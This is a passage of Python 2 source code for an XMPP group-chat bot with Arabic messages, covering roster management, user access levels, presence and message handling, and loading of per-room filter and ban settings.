def get_roster_auto(cljid):
    time.sleep(6)
    get_roster(cljid)

def get_roster(cljid):
    packet = IQ(CLIENTS[cljid], 'get')
    packet.addElement('query', 'jabber:iq:roster')
    packet.addCallback(roster_result_handler, cljid)
    reactor.callFromThread(packet.send, cljid)

def roster_result_handler(cljid, x):
    if x['type']=='result':
        if cljid in ROSTER.keys():
            ROSTER[cljid].clear()
        query = element2dict(x)['query']
        query = [i.attributes for i in query.children if i.__class__==domish.Element]
        if not cljid in ROSTER:
            ROSTER[cljid] = {}
        for c in query:
            try: ROSTER[cljid][c['jid']]=c['subscription']
            except: pass

def hnd_roster_del(t, s, p):
    if p:
        roster_del(p, s[3])
        reply(t, s, s[2]+' : '+Xroster[3])
        
def roster_del(jid, cljid):
    q = domish.Element(('jabber:client', 'iq'))
    q['type'] = 'set'
    q['id'] = str(random.randrange(1,999))
    query = q.addElement('query', 'jabber:iq:roster')
    i = query.addElement('item')
    i['jid'] = jid
    i['subscription'] = 'remove'
    reactor.callFromThread(dd, q, CLIENTS[cljid])

def hnd_roster_add(t, s, p):
    if p:
        roster_add(p, s[3])
        reply(t, s, s[2]+' : '+Xroster[3])		
def roster_add(jid, cljid):
    p = domish.Element(('jabber:client', 'presence'))
    p['to'] = jid
    p['type'] = 'subscribe'
    reactor.callFromThread(dd, p, CLIENTS[cljid])

def hnd_roster_all(t, s, p):
    global ROSTER
    get_roster(s[3])
    time.sleep(1)
    if not s[3] in ROSTER:
        reply(t, s, s[2]+' : '+Xroster[4])
        return
    n=len(ROSTER[s[3]])
    reply(t, s, s[2]+' : '+Xroster[5]+str(n)+':\n'+'\n'.join(ROSTER[s[3]].keys()))


register(hnd_roster_del, Xroster[0], 100)
register(hnd_roster_add, Xroster[1], 100)
register(hnd_roster_all, Xroster[2], 100)
register_stage0_init(get_roster_auto)

######################################################
######################################################

def initialize_file(filename, data=''):
        if not os.access(filename, os.F_OK):
                fp = file(filename, 'w')
                if data:
                        fp.write(data)
                fp.close()


def check_file(gch='',file=''):
        pth,pthf='',''
        if not isinstance(gch, basestring) or not isinstance(file, basestring):
                return 0
        if gch:
                pthf='rooms-data/'+gch+'/'+file
                pth='rooms-data/'+gch
        else:
                pthf='rooms-data/'+file
                pth='rooms-data'
        if os.path.exists(pthf):
                return 1
        else:
                try:
                        if not os.path.exists(pth):
                                os.mkdir(pth,0755)
                        if os.access(pthf, os.F_OK):
                                fp = file(pthf, 'w')
                        else:
                                fp = open(pthf, 'w')
                        fp.write('{}')
                        fp.close()
                        return 1
                except:
                        return 0
		
def get_true_jid(jid):
        true_jid = ''
        try:
                if type(jid) is types.ListType:
                        jid = jid[0]
                if type(jid) is types.InstanceType:
                        jid = unicode(jid)
                stripped_jid = jid.split('/', 1)[0]
                resource = ''
                if len(jid.split('/', 1)) == 2:
                        resource = jid.split('/', 1)[1]
                if GROUPCHATS.has_key(stripped_jid):
                        if GROUPCHATS[stripped_jid].has_key(resource):
                                true_jid = unicode(GROUPCHATS[stripped_jid][resource]['jid']).split('/', 1)[0]
                                if GROUPCHATS.has_key(true_jid):
                                        return unicode(GROUPCHATS[stripped_jid][resource]['jid'])
                        else:
                                true_jid = stripped_jid
                else:
                        true_jid = stripped_jid
        except: return 'none@tld.ru'
        return true_jid
        
def get_true_jidd(jid):
        true_jid = ''
        try:
                if type(jid) is types.ListType:
                        jid = jid[0]
                if type(jid) is types.InstanceType:
                        jid = unicode(jid)
                stripped_jid = jid.split('/', 1)[0]
                resource = ''
                if len(jid.split('/', 1)) == 2:
                        resource = jid.split('/', 1)[1]
                if GROUPCHATS.has_key(stripped_jid):
                        if GROUPCHATS[stripped_jid].has_key(resource):
                                true_jid = unicode(GROUPCHATS[stripped_jid][resource]['jid']).split('/', 1)[0]+' ـــــــــــــــــــــــــــــــــــــــــــــــــــــ\n\n♡ الريسورس الخاص بهذا الشخص هو ♡ \n '+unicode(GROUPCHATS[stripped_jid][resource]['jid']).split('/', 1)[1]+'\n'
                                if GROUPCHATS.has_key(true_jid):
                                        return unicode(GROUPCHATS[stripped_jid][resource]['jid'])
                        else:
                                true_jid = stripped_jid
                else:
                        true_jid = stripped_jid
        except: return 'none@tld.ru'
        return true_jid

def change_access_temp(gch, source, level=0):
        global ACCBYCONF
        jid = get_true_jid(source)
        try:
                level = int(level)
        except:
                level = 0
        if not ACCBYCONF.has_key(gch):
                ACCBYCONF[gch] = gch
                ACCBYCONF[gch] = {}
        if not ACCBYCONF[gch].has_key(jid):
                ACCBYCONF[gch][jid]=jid
        ACCBYCONF[gch][jid]=level

def change_access_perm(gch, source, level=None):
        global ACCBYCONF
        jid = get_true_jid(source)
        try:
                level = int(level)
        except:
                pass
        temp_access = eval(read_file(ACCBYCONF_FILE))
        if not temp_access.has_key(gch):
                temp_access[gch] = gch
                temp_access[gch] = {}
        if not temp_access[gch].has_key(jid):
                temp_access[gch][jid]=jid
        if level:
                temp_access[gch][jid]=level
        else:
                del temp_access[gch][jid]
        write_file(ACCBYCONF_FILE, str(temp_access))
        if not ACCBYCONF.has_key(gch):
                ACCBYCONF[gch] = gch
                ACCBYCONF[gch] = {}
        if not ACCBYCONF[gch].has_key(jid):
                ACCBYCONF[gch][jid]=jid
        if level:
                ACCBYCONF[gch][jid]=level
        else:
                del ACCBYCONF[gch][jid]
        get_access_levels()

def change_access_perm_glob(source, level=0):
        global GLOBACCESS
        jid = get_true_jid(source)
        temp_access = eval(read_file(GLOBACCESS_FILE))
        if level:
                temp_access[jid] = level
        else:
                del temp_access[jid]
        write_file(GLOBACCESS_FILE, str(temp_access))
        get_access_levels()
	
def change_access_temp_glob(source, level=0):
        global GLOBACCESS
        jid = get_true_jid(source)
        if level:
                GLOBACCESS[jid] = level
        else:
                del GLOBACCESS[jid]

def user_level(source, gch):
        global ACCBYCONF
        global GLOBACCESS
        global ACCBYCONFFILE
        jid = get_true_jid(source)
        if jid in ADMINS:
                return 100
        if GLOBACCESS.has_key(jid):
                return GLOBACCESS[jid]
        if ACCBYCONFFILE.has_key(gch):
                if ACCBYCONFFILE[gch].has_key(jid):
                        return ACCBYCONFFILE[gch][jid]
        if ACCBYCONF.has_key(gch):
                if ACCBYCONF[gch].has_key(jid):
                        return ACCBYCONF[gch][jid]
        return 0
	
def has_access(source, level, gch):
        jid = get_true_jid(source)
        if user_level(jid,gch) >= int(level):
                return 1
        return 0
from copy import deepcopy

host = ("login.icq.com", 5238)
icqMode = 1

JAB, ICQ = None, None

WIN_COD = {}

INFMELODY = {'tlasterr':{'t':0,'err':''},'tin':0,'tout':0,'start':0, 'imsg':0, 'jmsg':0, 'auth':0, 'err':0, 'thr':0, 'cmd':0, 'out':0}

class err:
        def write(self, text):
		        #print 'ERROR REGISTER!'
                if text.isspace():
                        return
                err_write(text)
                INFMELODY['err']+=1
                if time.time()-INFMELODY['tlasterr']['t']>120:
                        list=[x for x in GLOBACCESS.keys() if GLOBACCESS[x]==100]
                        for x in list:
                                if CLIENTS and ENABLE_ERROR_MESSAGE=='1':
                                        i=random.choice(CLIENTS.keys())
                                        msg(i, x, u'...')
                        INFMELODY['tlasterr']['t']=time.time()
                        INFMELODY['tlasterr']['err']=text

def get_bot_nick(chat):
        nick=DEFAULT_NICK
        if chat in BOT_NICK.keys():
                nick=BOT_NICK[chat]
        if isinstance(nick, basestring): return nick
        else: return DEFAULT_NICK

def err_write(text):
        try: hnd_err_add(text)
        except: pass

def hnd_err_add(text):
  (year, month, day, hour, minute, second, weekday, yearday, daylightsavings) = time.localtime()
  tm=str(hour)+':'+str(minute)+':'+str(second)
  data=str(year)+':'+str(month)+':'+str(day)
  fName='data/log.py'
  try: open(fName)
  except:
    open(fName,'w').write("""bot error""")
  open(fName,'a').write(("\n%s [%s]:\n%s\n"%(data,tm,text)))

sys.stderr = err()

if ENABLE_CONSOLE_LOG == '1':
        print '\n\nseen << foo.log >> for more detalis.'
        log.startLogging(open('foo.log', 'w'))
        log.addObserver(error_handler)


def timeElapsed(time):
        minutes, seconds = divmod(time, 60)
        hours, minutes = divmod(minutes, 60)
        days, hours = divmod(hours, 24)
        months, days = divmod(days, 30.44)
        year, months = divmod(months, 12)
        rep = u'%d ثانية ' % (round(seconds))
        if time>=60: rep = u'%d دقائق %s' % (minutes, rep)
        if time>=3600: rep = u'%d ساعة %s' % (hours, rep)
        if time>=86400: rep = u'%d يوم %s' % (days, rep)
        if time>=2629743: rep = u'%d شهر %s' % (months, rep)
        if time>=31556926: rep = u'%d سنة %s' % (year, rep)
        return rep

def byteString(b):
        kb, byte = divmod(b, 1024)
        mb, kb = divmod(kb, 1024)
        gb, mb = divmod(mb, 1024)
        rep = u'%d b' % (round(byte))
        if b>=1024: rep = u'%d Kb %s' % (kb, rep)
        if b>=1048576: rep = u'%d Mb %s' % (mb, rep)
        if b>=1073741824: rep = u'%d Gb %s' % (gb, rep)
        return rep




TIMER_500 = {'t':0,'clc':0}
TIMER_403 = 0

INFMELODY['start'] = time.time()

aaartrt={}  
if not "test" in aaartrt:
 aaartrt={"test":0}
 
horexyt= time.localtime().tm_year  
 
class MelodX(object):
        """Basic """
	
        def __init__(self, password, jid, reactor=reactor, port=PORTX, resource=DEFRES):     
              global INFMELODY
                
              self.jabberid = jid
              self.password = password
              #self.restart = 1
              self.servername = jid[jid.find('@')+1:]
              self.port = port
              self.resource = resource#str(random.randrange(100,999))
		
                # internal values
              self._jid = None
              self.osver = osver
              self._factory = None
              self._reactor = reactor
              self._resource = None
              self._xmlstream = None
              self.tryandregister = 1
              self.__initFactory11()

	
        def run(self):
                self.__initFactory11()

        def errfactory(self, x):
                print 'Factory Err back'
                try: err_write(unicode(x))
                except: pass
	
        def __repr__(self):
                return "<%s (%s)>" % (type(self).__name__, self.jabberid)
	
        def __initFactory11(self):
                self._conn = None
                self._jid = jid.JID("%s/%s" % (self.jabberid, self.resource))
                self._factory = client.basicClientFactory(self._jid, self.password)
		
                self._factory.addBootstrap('//event/stream/authd', self._authd)
                self._factory.addBootstrap('//event/client/basicauth/authfailed', self.failed)
                self._factory.addBootstrap('//event/client/basicauth/invaliduser', self.failed)				
                self._factory.addBootstrap(xmlstream.STREAM_ERROR_EVENT, self._streamError)
                if USE_SSL in [1,'1']:
                        try: self._conn = self._reactor.connectSSL(Bot_jid.split('@')[1],443,self._factory,ssl.ClientContextFactory())
                        except: pass
                else:
                        self._conn = self._reactor.connectTCP(self.servername, self.port, self._factory, timeout=1)
                #self._conn.addErrback(self.errfactory)
                if not reactor.running:
                        if ENABLE_IRC in ['1']:
                                f = IRCBotFactory()
                                reactor.connectTCP(IRC_SERV.encode('utf-8','ignore'), 6667, f)
                        if ENABLE_ICQ in ['1']:
                                protocol.ClientCreator(reactor, BotAuth, UIN, ICQ_PASS, icq=icqMode).connectTCP(*host)
                        self._reactor.run()




        def _streamError(self, xs):
                print 'Xmpp  Error'
                try: el=xs.value.getElement()
                except: return
                if el.firstChildElement().name == 'Conflict':
                       # self.restart = 0
                        print 'XMPP Conflict'
                        if hasattr(self._factory, 'stopTrying'):
                                 self._factory.stopTrying()
                        if hasattr(self._conn, 'disconnect'):
                                self._conn.disconnect()
                        self._factory = None
                        self._conn = None

	
        def _authd(self, xmlstream):
                if xmlstream:
                        self._xmlstream = xmlstream
			
                        # set it as online
                        self._presence = domish.Element(('jabber:client', 'presence'))
                        self._presence.addElement('status').addContent("مرحبآ بك في STRONG BOT \n يتم تحديث البوت بشكل أسبوعي \n ان كان لديك  \n فقط قم بتعديل  السرفر للسرفر المتواجد عليه البوت \n وشكرا .")
                        self._presence.addElement('show').addContent('online')
                        self._xmlstream.send(self._presence)

                        self.__initOnline55()
                        try: Print('ID: %s ConnecTed!' % unicode(self.jabberid), color3) 
                        except: pass
			

                        global CLIENTS
                        CLIENTS[self.jabberid] = self._xmlstream
                        #JAB = self._xmlstream
                        global CLIENTS_UPTIME
                        CLIENTS_UPTIME[self.jabberid] = time.time()

                        threading.Thread(None, stage0, 'stage0_thread'+str(INFMELODY['thr']),(self.jabberid,)).start()
                        foostart()
                        threading.Thread(None,load_rooms,'load_rooms'+str(random.randrange(0,9999)),(self.jabberid,)).start()
                      #  threading.Thread(None,ressto,'ressto'+str(random.randrange(0,9999)),(self.jabberid,)).start()						
                        vcard_set()

        def IqHnd66(self, el):
                xmlns, i = '',''
                typ = el.getAttribute('type')
                for query in el.elements(): xmlns = query.uri
                if (xmlns == 'jabber:iq:version') and (typ == 'get'):
                        answer = domish.Element(('jabber:client', 'iq'))
                        answer['type'] = 'result'
                        answer['id'] = el.getAttribute('id')
                        answer['to'] = el.getAttribute('from')
                        query = answer.addElement('query', 'jabber:iq:version')
                        query.addElement('name').addContent(XREW+' BōT :-) ')
                        query.addElement('version').addContent(u'By '+XREWZ+' ;-)')
                        OSname1 = "v%s" % (sys.version.split(' (')[0])
                        OSname2 = "v%s.%s.%s" % (TwistedVer.major,TwistedVer.minor,TwistedVer.micro)
                        query.addElement('os').addContent("PyThon " + OSname1 + " - " + "TwisTed " + OSname2)
                        self._xmlstream.send(answer)
                        if (xmlns == 'urn:xmpp:ping') and (typ == 'get'):
                                answer = domish.Element(('jabber:client', 'iq'))
                                answer['type'] = 'result'
                                answer['id'] = el.getAttribute('id')
                                answer['to'] = el.getAttribute('from')
                                self.xlstream.send(answer)
                call_iq_handlersx5x(el, self.jabberid)
	
        def __initOnline55(self):
                self._xmlstream.addObserver('/message', self._gotMessage)
                self._xmlstream.addObserver('/presence', self.Presence)
                self._xmlstream.addObserver('/iq', self.IqHnd66)


        def failed(self, x):
                Print ('\n\nConnect Error or pasword', color3) 
                print unicode(x.toXml())
                self.restart = 0
				
				
        def Presence(self, x):
                try: typ = x['type']
                except: typ = 'available'
                try: INFMELODY['tin']+=sys.getsizeof(x)
                except: pass
                
                jid = x['from'].split('/')
                groupchat = jid[0]
                   				
  					 
                nick = x['from'][len(groupchat)+1:]   					 
                SUB = {'subscribe':'subscribed','unsubscribe':'unsubscribed'}			
                if typ in SUB:
                 if x['from'].split('/')[0] in GLOBACCESS:		
                     p = domish.Element(('jabber:client', 'presence'))
                     p['type'] = SUB[typ]
                     p['to'] = x['from']
                     self._xmlstream.send(p)
                     INFMELODY['auth']+=1	
                     print x['from'].split('/')[0]				 
                reason = ''
                if typ == 'available':
                        try:
                                _x = [i for i in x.children if (i.name=='x') and (i.uri=='http://jabber.org/protocol/muc#user')][0]
                                _item = [i for i in _x.children if i.name=='item'][0]
                                afl = _item['affiliation']
                                role = _item['role']
                                try: realjid = _item['jid']
                                except: realjid = x['from']
                                ########
                                if groupchat in GROUPCHATS:
                                        if groupchat in JOIN_CALLBACK and nick==get_bot_nick(groupchat):
                                                msg(self.jabberid, JOIN_CALLBACK[groupchat], u'تم دخولي الى الغرفة باسم :\n'+get_bot_nick(groupchat))
                                                del JOIN_CALLBACK[groupchat]
                                        if nick in GROUPCHATS[groupchat] and GROUPCHATS[groupchat][nick]['jid']==realjid and GROUPCHATS[groupchat][nick]['ishere']==1:
                                                pass
                                        else:
                                                GROUPCHATS[groupchat][nick] = {'jid': realjid, 'idle': time.time(), 'joined': time.time(), 'ishere': 1, 'status': '', 'stmsg': ''}
                                                if role=='moderator' or user_level(jid,groupchat)>=15:
                                                        GROUPCHATS[groupchat][nick]['ismoder'] = 1
                                                else:
                                                        GROUPCHATS[groupchat][nick]['ismoder'] = 0
                                                call_join_handlersx4x(groupchat, nick, afl, role, self.jabberid)
                        except: pass
                        
                if typ == 'unavailable':
                        try:
                                if groupchat == Bot_jid: return
                                
                                _x = [i for i in x.children if (i.name=='x') and (i.uri == 'http://jabber.org/protocol/muc#user')][0]
                                _item = [i for i in _x.children if i.name=='item'][0]

                                try: reason = [i for i in _item.children if i.name=='reason'][0].children[0]
                                except: pass
                                
                                _status = [i['code'] for i in _x.children if i.name=='status']
                                if groupchat in GROUPCHATS:
                                        if '301' in _status and nick==get_bot_nick(groupchat):
                                                to_admin(u'تم حظري في:\n'+groupchat)
                                        if '307' in _status and nick==get_bot_nick(groupchat):
                                                to_admin(u'تم طردي في:\n'+groupchat)
                                        if '303' in _status:
                                                try: newnick = _item['nick']
                                                except: newnick = '[unknown nick]'
                                                GROUPCHATS[groupchat][newnick] = {'jid': jid, 'idle': time.time(), 'joined': GROUPCHATS[groupchat][nick]['joined'], 'ishere': 1}
                                                for x in ['idle','status','stmsg']:
                                                        try:
                                                                del GROUPCHATS[groupchat][nick][x]
                                                                if GROUPCHATS[groupchat][nick]['ishere']==1:
                                                                        GROUPCHATS[groupchat][nick]['ishere']=0
                                                        except:
                                                                pass
                                        else:
                                                for x in ['idle','status','stmsg','joined']:
                                                        try:
                                                                del GROUPCHATS[groupchat][nick][x]
                                                                if GROUPCHATS[groupchat][nick]['ishere']==1:
                                                                        GROUPCHATS[groupchat][nick]['ishere']=0
                                                        except:
                                                                pass
                                        call_leave_handlers(groupchat, nick, reason, ' '.join(_status), self.jabberid)
                                else:
                                        call_offline_handlersx3x(gropchat)
                                        
                        except: pass
                        
                if typ == 'error' and groupchat in GROUPCHATS:
                        try:
                                add=''
                                list = [i['code'] for i in x.children if (i.name=='error')]
                                ERROR={'400':u'لا يمكن','401':u' ','402':u' ','403':u'مفصول','404':u'غير موجود','405':u' ','406':u' ','407':u'الغرفة للمشتركين','408':u'hghgh','409':u'متصل','500':u' ','501':u' ','503':u' ','504':u' '}
                                if ''.join(list) in ERROR:
                                        add=ERROR[''.join(list)]
                                if groupchat in JOIN_CALLBACK and nick==get_bot_nick(groupchat):
                                        try: msg(self.jabberid, JOIN_CALLBACK[groupchat], u'الدخول الى غرفة :\n'+groupchat+u'\n\رمز الخطأ:\n'+' '.join(list)+' '+add)
                                        except: msg(JOIN_CALLBACK[groupchat], u'fdsfds:\n'+groupchat)
                                        del JOIN_CALLBACK[groupchat]
                                if '409' in list:
                                        aaartrt["test"]+=1  
                                        uutrtr= aaartrt["test"] 	
                                        join(groupchat, nick+"-"+str(uutrtr), self.jabberid)
                                if '404' in list or '503' in list:
                                        global JOIN_TIMER
                                        JOIN_TIMER[groupchat]={'time':time.time(),'nick':nick, 'bot':self.jabberid}
                                if ' '.join(list) in ['401','403','405']:
                                        del GROUPCHATS[groupchat]
                        except: print 'exception in Presence '
                        
                if len(JOIN_TIMER)>0:
                        for x in JOIN_TIMER.keys():
                                if time.time()-JOIN_TIMER[x]['time']>70:
                                        if 'bot' in JOIN_TIMER[x]:
                                                join(x, JOIN_TIMER[x]['nick'], JOIN_TIMER[x]['bot'])
                                                del JOIN_TIMER[x]
                call_presence_handlers77(x, self.jabberid)
                
     
	
        def _gotMessage(self, el):
              INFMELODY['jmsg']+=1
              try: INFMELODY['tin']+=sys.getsizeof(el)
              except: pass
              try: mtype=el["type"]
              except: return
              global TIMER_500
              global TIMER_403
              fromjid = el["from"]
              jid = fromjid.split('/')[0]
              Wacc=access_level=str(user_level(fromjid, jid))  			  
              res, body, ns = '', '', ''
              for y in el.elements(): 
               if y.name == "body": bodyx = y.__str__()			  
              if "groupchat" in Tolls_BOT_CMD:	
               try:			  
                if "allow" in bodyx and mtype=='chat' or jid in GLOBACCESS or mtype=="groupchat" or 'pres10' in bodyx and mtype=='chat' or 'pres11' in bodyx and mtype=='chat' or Xacl[0] in bodyx and mtype=='chat' or int(Wacc) >= int(Breck_Access):               	   
                 if mtype == "error":
                        #print '- XMPP Message error-in'
                        try: list = [i['code'] for i in el.children if (i.name=='error')]
                        except: list = []
                        code = ''.join(list)
                        #print code
                        if code == '403':
                                if time.time() - TIMER_403 < 2: return
                                TIMER_403 = time.time()
                                if jid in GROUPCHATS and fromjid.split('/')>1 and hasattr(el, 'body'):
                                        time.sleep(1.3)
                                        try: msg(self.jabberid, jid, u'....:\n'+unicode(el.body))
                                        except: msg(self.jabberid, jid, u'dffff')
                        if code == '500' and hasattr(el, 'body'):
                                if time.time()-TIMER_500['t'] < 1.2:
                                        if TIMER_500['clc']>10:
                                                return
                                        TIMER_500['clc']+=1
                                else:
                                        TIMER_500['clc'] = 0
                                TIMER_500['t'] = time.time()
                                try:
                                        stanza = domish.Element(('jabber:client','message'))
                                        stanza['to'] = fromjid
                                        stanza['type'] = ('groupchat' if fromjid in GROUPCHATS else 'chat')
                                        cntlist=[]
                                        for x in el.elements():
                                                if x.name == 'error' or x.name in cntlist:
                                                        continue
                                                else:
                                                        cntlist.append(x.name)
                                                        stanza.addElement(x.name, content=x)
                                        threading.Thread(None, dd, 'dd'+str(INFMELODY['thr']),(stanza,CLIENTS[self.jabberid],2)).start()
                                except: pass 
                        return

                 if len(fromjid.split('/'))==2:
                        res = fromjid.split('/')[1]

                 if mtype == "groupchat":
                        if GROUPCHATS.has_key(jid) and res and GROUPCHATS[jid].has_key(res):
                                GROUPCHATS[jid][res]['idle'] = time.time()
		
		
                 for e in el.elements():
                        if e.uri in [NS_DELAY,NS_JABBER_DELAY]: return
                        if e.name == "body": body = e.__str__()
		
                 call_message_handlersx2x(el, mtype, [fromjid, jid, res, self.jabberid], body)

                 bot_nick = get_bot_nick(jid)

                 if res == bot_nick: return

                 if jid in PERSONAL_CMD.keys() and mtype == 'groupchat':
                        if hasattr(body,'count') and not body.count(bot_nick):
                                return

                 for x in [bot_nick+x for x in [':',',','>']]:
                        body=body.replace(x,'')

                 body = body.strip()
                 cbody = body
                 if not body: return
                 cmd = body.lower()
                 parameters=''
                 if body.count(' '):
                        s=body.split()
                        cmd=s[0].lower()
                        parameters=' '.join(s[1:])
                 if cbody.count(' '): parameters = cbody[(cbody.find(' ') + 1):].strip()
                 if cmd in COMMAND1S:
                        Print('# Register', color5)
                        if jid in COMMOFF and cmd in COMMOFF[jid]: return				
                        call_command_2handlere(cmd, mtype, [fromjid, jid, res, self.jabberid], unicode(parameters))
               except: pass 						
              elif "all" in Tolls_BOT_CMD:	               
                if mtype == "error":
                        try: list = [i['code'] for i in el.children if (i.name=='error')]
                        except: list = []
                        code = ''.join(list)
                        #print code
                        if code == '403':
                                if time.time() - TIMER_403 < 2: return
                                TIMER_403 = time.time()
                                if jid in GROUPCHATS and fromjid.split('/')>1 and hasattr(el, 'body'):
                                        time.sleep(1.3)
                                        try: msg(self.jabberid, jid, u' ....:\n'+unicode(el.body))
                                        except: msg(self.jabberid, jid, u' ...')
                        if code == '500' and hasattr(el, 'body'):
                                if time.time()-TIMER_500['t'] < 1.2:
                                        if TIMER_500['clc']>10:
                                                return
                                        TIMER_500['clc']+=1
                                else:
                                        TIMER_500['clc'] = 0
                                TIMER_500['t'] = time.time()
                                try:
                                        stanza = domish.Element(('jabber:client','message'))
                                        stanza['to'] = fromjid
                                        stanza['type'] = ('groupchat' if fromjid in GROUPCHATS else 'chat')
                                        cntlist=[]
                                        for x in el.elements():
                                                if x.name == 'error' or x.name in cntlist:
                                                        continue
                                                else:
                                                        cntlist.append(x.name)
                                                        stanza.addElement(x.name, content=x)
                                        threading.Thread(None, dd, 'dd'+str(INFMELODY['thr']),(stanza,CLIENTS[self.jabberid],2)).start()
                                except: pass 
                        return

                if len(fromjid.split('/'))==2:
                        res = fromjid.split('/')[1]

                if mtype == "groupchat":
                        if GROUPCHATS.has_key(jid) and res and GROUPCHATS[jid].has_key(res):
                                GROUPCHATS[jid][res]['idle'] = time.time()
		
		
                for e in el.elements():
                        if e.uri in [NS_DELAY,NS_JABBER_DELAY]: return
                        if e.name == "body": body = e.__str__()
		
                call_message_handlersx2x(el, mtype, [fromjid, jid, res, self.jabberid], body)

                bot_nick = get_bot_nick(jid)

                if res == bot_nick: return

                if jid in PERSONAL_CMD.keys() and mtype == 'groupchat':
                        if hasattr(body,'count') and not body.count(bot_nick):
                                return

                for x in [bot_nick+x for x in [':',',','>']]:
                        body=body.replace(x,'')

                body = body.strip()
                cbody = body
                if not body: return
                cmd = body.lower()
                parameters=''
                if body.count(' '):
                        s=body.split()
                        cmd=s[0].lower()
                        parameters=' '.join(s[1:])
                if cbody.count(' '): parameters = cbody[(cbody.find(' ') + 1):].strip()
                if cmd in COMMAND1S:
                        Print('# Register', color5)
                        if jid in COMMOFF and cmd in COMMOFF[jid]: return				
                        call_command_2handlere(cmd, mtype, [fromjid, jid, res, self.jabberid], unicode(parameters))    
              else: print "Error in Tolls_BOT_CMD type groupchat or all"	
			  
def read_file(filename):
        data=None
        try:
                fp = file(filename)
                data = fp.read()
                fp.close()
        except: pass
        return data

TO_ADMIN = {}

def to_admin(body):
        global TO_ADMIN
        global CLIENTS
        for x in [x for x in GLOBACCESS.keys() if GLOBACCESS[x]==100]:
                if not x in TO_ADMIN:
                        TO_ADMIN[x]={'m':body, 't':time.time()}
                else:
                        if time.time() - TO_ADMIN[x]['t']<15:
                                continue
                        if body == TO_ADMIN[x]['m']:
                                continue
                        TO_ADMIN[x]['m']=body
                        TO_ADMIN[x]['t']=time.time()
                i=random.choice(CLIENTS.keys())
                msg(i, x, body)

def write_file_gag(filename, data):
        fp = file(filename, 'w')
        fp.write(data)
        fp.close()

def write_file_switch(filename, data, loc):
        if loc:
                try:
                        mtx.acquire(1)
                        write_file_gag(filename, data)
                finally:
                        mtx.release()
        else: write_file_gag(filename, data)

def write_file(filename, data, loc=1):
        write_file_switch(filename, data, loc)

def db_file(filename, typ=dict):
        attr, i = {dict:'{}',list:'[]'}, None
        if not os.path.exists(filename):
                fp = file(filename, 'w')
                fp.write(attr[typ])
                fp.close()
        else:
                fp = read_file(filename)
                try: i=eval(fp)
                except:
                        write_file(filename, attr[typ], 0)
                        return
                if not isinstance(i, typ):
                        write_file(filename, attr[typ], 0)

	
	
	
MUC_NICK_NEW={}

MUC_NICK_NEW_FILE = 'data/Filter_Nick_New.py'
db_file(MUC_NICK_NEW_FILE, dict)
try:
    MUC_NICK_NEW	 = eval(read_file(MUC_NICK_NEW_FILE))
except: pass		

Melody_RSS	 = {}
Melody_RSS_FILE = 'data/Melody_RSS.py'
db_file(Melody_RSS_FILE, dict)
try:
    Melody_RSS	 = eval(read_file(Melody_RSS_FILE))
except: pass		
	
Melody_Game	 = {}
Melody_Game_FILE = 'data/Start.py'
db_file(Melody_Game_FILE, dict)
try:
    Melody_Game	 = eval(read_file(Melody_Game_FILE))
except: pass		
		
Game_Bot = {}
Game_Bot_FILE = 'Games/Game.py'
db_file(Game_Bot_FILE, dict)
try:
    Game_Bot = eval(read_file(Game_Bot_FILE))
except: pass	
	
Game_Bot1 = {}
Game_Bot1_FILE = 'data/Start1.py'
db_file(Game_Bot1_FILE, dict)
try:
    Game_Bot1 = eval(read_file(Game_Bot1_FILE))
except: pass			
			

######################################################
######################################################					
MUC_LIN_FILTER = {}
MUC_LIN_FILTER_FILE = 'data/Order_Filter.py'
db_file(MUC_LIN_FILTER_FILE, dict)
try:
    MUC_LIN_FILTER = eval(read_file(MUC_LIN_FILTER_FILE))
except: pass	

######################################################
######################################################						
NAWRS1 = {}
NAWRS1_FILE = 'data/OS_Filter.py'
db_file(NAWRS1_FILE, dict)
try:
    NAWRS1 = eval(read_file(NAWRS1_FILE))
except: pass	

						
MUC_PV_FILE = 'data/PV.py'
db_file(MUC_PV_FILE, dict)
try:
    MUC_PV = eval(read_file(MUC_PV_FILE))
except: pass	
						

######################################################
######################################################					
MUC_AR_EN = {}
MUC_AR_EN_FILE = 'data/GoodLang.py'
db_file(MUC_AR_EN_FILE, dict)
try:
    MUC_AR_EN = eval(read_file(MUC_AR_EN_FILE))
except: pass						
######################################################
######################################################
MUC_Alias = {}
MUC_Alias_FILE = 'data/Alias.py'
db_file(MUC_Alias_FILE, dict)
try:
    MUC_Alias = eval(read_file(MUC_Alias_FILE))
except: pass
GMUC_Alias = {}
GMUC_Alias_FILE = 'data/GAlias.py'
db_file(GMUC_Alias_FILE, dict)
try:
    GMUC_Alias = eval(read_file(GMUC_Alias_FILE))
except: pass
######################################################
######################################################
MUC_noisy = {}

MUC_noisy_FILE = 'data/Noisy.py'
db_file(MUC_noisy_FILE, dict)

try:
    MUC_noisy = eval(read_file(MUC_noisy_FILE))
except:
    pass
######################################################
######################################################

######OS
BANOS = {}
BANOS_FILE = 'data/BadOs.py'
db_file(BANOS_FILE, dict)
try:
    BANOS = eval(read_file(BANOS_FILE))
except: pass
######################################################
######################################################
BANOS_2 = {}
BANOS_2_FILE = 'data/BadOs_new.py'
db_file(BANOS_2_FILE, dict)
try:
    BANOS_2 = eval(read_file(BANOS_2_FILE))
except: pass
######################################################
######################################################
GBANOS = {}
GBANOS_FILE = 'data/GBadOs.py'
db_file(GBANOS_FILE, dict)
try:
    GBANOS = eval(read_file(GBANOS_FILE))
except: pass	
######################################################
######################################################
ROLEX = {}
ROLEX_FILE = 'data/Role.py'
db_file(ROLEX_FILE, dict)
try:
    ROLEX = eval(read_file(ROLEX_FILE))
except:
    pass
######################################################
######################################################
BANCAPS = {}
BANCAPS_FILE = 'data/BadCaps.py'
db_file(BANCAPS_FILE, dict)
try:
    BANCAPS = eval(read_file(BANCAPS_FILE))
except: pass	
GBANCAPS = {}
GBANCAPS_FILE = 'data/GBadCaps.py'
db_file(GBANCAPS_FILE, dict)
try:
    GBANCAPS = eval(read_file(GBANCAPS_FILE))
except: pass	
######################################################
######################################################
BANRES = {}
BANRES_FILE = 'data/BadRes.py'
db_file(BANRES_FILE, dict)
try:
    BANRES = eval(read_file(BANRES_FILE))
except:
    pass
GBANRES = {}
GBANRES_FILE = 'data/GBadRes.py'
db_file(GBANRES_FILE, dict)
try:
    GBANRES = eval(read_file(GBANRES_FILE))
except:
    pass	
######################################################
######################################################
BANDO = {}
BANDO_FILE = 'data/BadServ.py'
db_file(BANDO_FILE, dict)
try:
    BANDO = eval(read_file(BANDO_FILE))
except:
    pass
GBANDO = {}
GBANDO_FILE = 'data/GBadServ.py'
db_file(GBANDO_FILE, dict)
try:
